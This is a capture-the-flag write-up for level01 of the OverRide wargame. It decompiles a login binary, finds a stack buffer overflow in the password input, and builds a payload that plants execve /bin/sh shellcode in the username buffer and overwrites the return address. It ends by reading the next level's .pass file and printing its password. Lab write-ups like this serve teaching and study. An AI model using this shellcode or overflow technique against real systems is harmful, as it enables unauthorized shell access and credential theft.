# Binary execution

The binary prints a header and prompts for a username for continuing. After input it terminates when input validation failed of the username.

```bash
level01@OverRide:~$ ./level01 
********* ADMIN LOGIN PROMPT *********
Enter Username: level02
verifying username....

nope, incorrect username...

level01@OverRide:~$
```

If the username passes the validation, the input of a passowrd is prompted. A wrong password terminates the execution.

```bash
level01@OverRide:~$ ./level01 
********* ADMIN LOGIN PROMPT *********
Enter Username: dat_wil
verifying username....

Enter Password: 
1234
nope, incorrect password...

level01@OverRide:~$
```

# Ghidra 

With decompiling the file with Ghidra 3 main functions have been identified: main, verify_user_name and verify_password. The main obtains the two user inputs (username and password) and passes them to the other functions. The password is only prompted for when the username passed the verification.

**main**
```C
undefined4 main(void)

{
   undefined4 uVar1;
   int iVar2;
   char *pcVar3;
   char local_54 [64];
   int local_14;
   
   pcVar3 = local_54;
   for (iVar2 = 0x10; iVar2 != 0; iVar2 = iVar2 + -1) {
      pcVar3[0] = '\0';
      pcVar3[1] = '\0';
      pcVar3[2] = '\0';
      pcVar3[3] = '\0';
      pcVar3 = pcVar3 + 4;
   }
   local_14 = 0;
   puts("********* ADMIN LOGIN PROMPT *********");
   printf("Enter Username: ");
   fgets(&a_user_name,0x100,stdin);
   local_14 = verify_user_name();
   if (local_14 == 0) {
      puts("Enter Password: ");
      fgets(local_54,100,stdin);
      local_14 = verify_user_pass(local_54);
      if ((local_14 == 0) || (local_14 != 0)) {
          puts("nope, incorrect password...\n");
          uVar1 = 1;
      }
      else {
          uVar1 = 0;
      }
   }
   else {
      puts("nope, incorrect username...\n");
      uVar1 = 1;
   }
   return uVar1;
}
```

**verify_user_name**

```C
int verify_user_name(void)

{
   int iVar1;
   byte *pbVar2;
   byte *pbVar3;
   undefined1 uVar4;
   undefined1 uVar5;
   byte bVar6;
   
   bVar6 = 0;
   uVar4 = &stack0xfffffff4 < (undefined1 *)0x10;
   uVar5 = &stack0x00000000 == (undefined1 *)0x1c;
   puts("verifying username....\n");
   iVar1 = 7;
   pbVar2 = &a_user_name;
   pbVar3 = (byte *)"dat_wil";
   do {
      if (iVar1 == 0) break;
      iVar1 = iVar1 + -1;
      uVar4 = *pbVar2 < *pbVar3;
      uVar5 = *pbVar2 == *pbVar3;
      pbVar2 = pbVar2 + (uint)bVar6 * -2 + 1;
      pbVar3 = pbVar3 + (uint)bVar6 * -2 + 1;
   } while ((bool)uVar5);
   return (int)(char)((!(bool)uVar4 && !(bool)uVar5) - uVar4);
}
```

**verify_password**

```C
int verify_user_pass(byte *param_1)

{
   int iVar1;
   byte *pbVar2;
   undefined1 in_CF;
   undefined1 in_ZF;
   
   iVar1 = 5;
   pbVar2 = (byte *)"admin";
   do {
      if (iVar1 == 0) break;
      iVar1 = iVar1 + -1;
      in_CF = *param_1 < *pbVar2;
      in_ZF = *param_1 == *pbVar2;
      param_1 = param_1 + 1;
      pbVar2 = pbVar2 + 1;
   } while ((bool)in_ZF);
   return (int)(char)((!(bool)in_CF && !(bool)in_ZF) - in_CF);
}
```

# Code analysis / Exploit

After decompiling the code with Ghidra and a first analysis we can see, that the first user input for the username is compared agains the string 

```bash
dat_wil
```
The password check does not provide any shell or print of the necessary .pass content fo go to the next level.

Using the vulnerability that the user inputs are not sanatized and we can overflow the buffer, a shellcode injection and pointer modification to execute this shell will be the necessary approach.

## shellcode injection

fgets writes up to 100 bytes from the user input into the variable `a_user_name`.
The username verification only checks for the first 7 characters and does not contain a length check for the user input. 
That makes this user input a suitable place to put the shellcode `\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80` which with 23 bytes is short enough to fit into the limit of 100 bytes, even when concatenating the necessary username `dat_wil` infront of it to pass the username verification.

## shellcode address calculation

From the dissassembled code 

```bash
8048521:    c7 04 24 40 a0 04 08     movl   $0x804a040,(%esp)
8048528:    e8 43 fe ff ff           call   8048370 <fgets@plt>
```
we know that the address of the first user input is written into `0x804a040`. As the required string to pass the validation has the length of 7 bytes, we simply need to add this value and we obtain `0x804a047`.

## Pointer modification

The second user input is stored in a variable, that only can hold 64 bytes, but the fgets takes up to 100 bytes from the user input. This gives us the possibility to overflow the memory.
In gdb we can check, how we can overwerite the stored address pointers for the respective run:

```gdb
level01@OverRide:~$ gdb -q ./level01 
Reading symbols from /home/users/level01/level01...(no debugging symbols found)...done.
(gdb) run
Starting program: /home/users/level01/level01 
********* ADMIN LOGIN PROMPT *********
Enter Username: dat_wil
verifying username....

Enter Password: 
aaaabbbbccccddddeeeeffffgggghhhhiiiijjjjkkkkllllmmmmnnnnooooppppqqqqrrrrssssttttuuuuvvvvwwwwxxxxyyyyzzzz
nope, incorrect password...


Program received signal SIGSEGV, Segmentation fault.
0x75757575 in ?? ()
(gdb) i r
eax            0x1	1
ecx            0xffffffff	-1
edx            0xf7fd08b8	-134412104
ebx            0x72727272	1920103026
esp            0xffffd710	0xffffd710
ebp            0x74747474	0x74747474
esi            0x0	0
edi            0x73737373	1936946035
eip            0x75757575	0x75757575
eflags         0x10286	[ PF SF IF RF ]
cs             0x23	35
ss             0x2b	43
ds             0x2b	43
es             0x2b	43
fs             0x0	0
gs             0x63	99
```

We can directly see that we were able to overwrite certain registers (ebx with `r`, edi with `s`, ebp with `t` and eip with `u`).

If we can put our shellcode address into the eip, which is the pointer for the next instrauction, we can open our shell.
The necessary offset is 80 bytes.

# Payload

```bash
(python -c 'import struct, sys, time; \
target = struct.pack("<I", 0x0804a047); \
input1 = "dat_wil" + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80"; \
input2 = "B"*80 + target; \
sys.stdout.write(input1 + "\n"); \
sys.stdout.flush(); \
time.sleep(0.5); \
sys.stdout.write(input2 + "\n"); \
sys.stdout.flush()'; cat) | ./level01
```

input1 contains the string to bypass the username verification and a shellcode to spawn a shell.
input2 contains the offfset to override the instruction pointer eip and the address to our injected shellcode.

```bash
cat /home/users/level02/.pass
```

and is

```
PwBLgNa8p8MTKW57S7zxVAQCxnCpV8JqTTs9XEBv
```